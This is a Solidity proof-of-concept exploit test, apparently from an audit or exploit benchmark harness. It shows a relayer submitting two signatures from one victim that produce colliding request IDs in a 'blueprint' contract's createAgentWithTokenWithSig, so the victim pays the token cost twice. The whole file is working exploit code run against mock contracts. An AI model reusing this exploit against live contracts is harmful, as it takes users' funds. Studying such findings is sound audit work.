// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L08_r1 is ExhibitHarness {
    uint256 constant COST = 100e18;
    bytes32 constant PROJECT_ID = bytes32(uint256(1));
    string constant PROPOSAL = "proposal";
    string constant URL1 = "url1";
    string constant URL2 = "url2";
    address constant WORKER = address(0);

    address signer;
    address relayer;

    function exploit() internal override {
        signer = vm.addr(0xA11CE);
        relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        _setup();

        (bytes memory sig1, ) = generateSignature(PROJECT_ID, PROPOSAL, URL1);
        (bytes memory sig2, ) = generateSignature(PROJECT_ID, PROPOSAL, URL2);

        vm.prank(relayer);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, WORKER, URL1, address(mockToken), sig1
        );

        vm.prank(relayer);
        bool secondOk;
        bytes32 req2;
        try blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, WORKER, URL2, address(mockToken), sig2
        ) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "second request reverted");
        assertEq(req1, req2, "request IDs should collide");
        assertEq(mockToken.balanceOf(signer), 1000e18 - 2 * COST, "victim should have paid twice");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
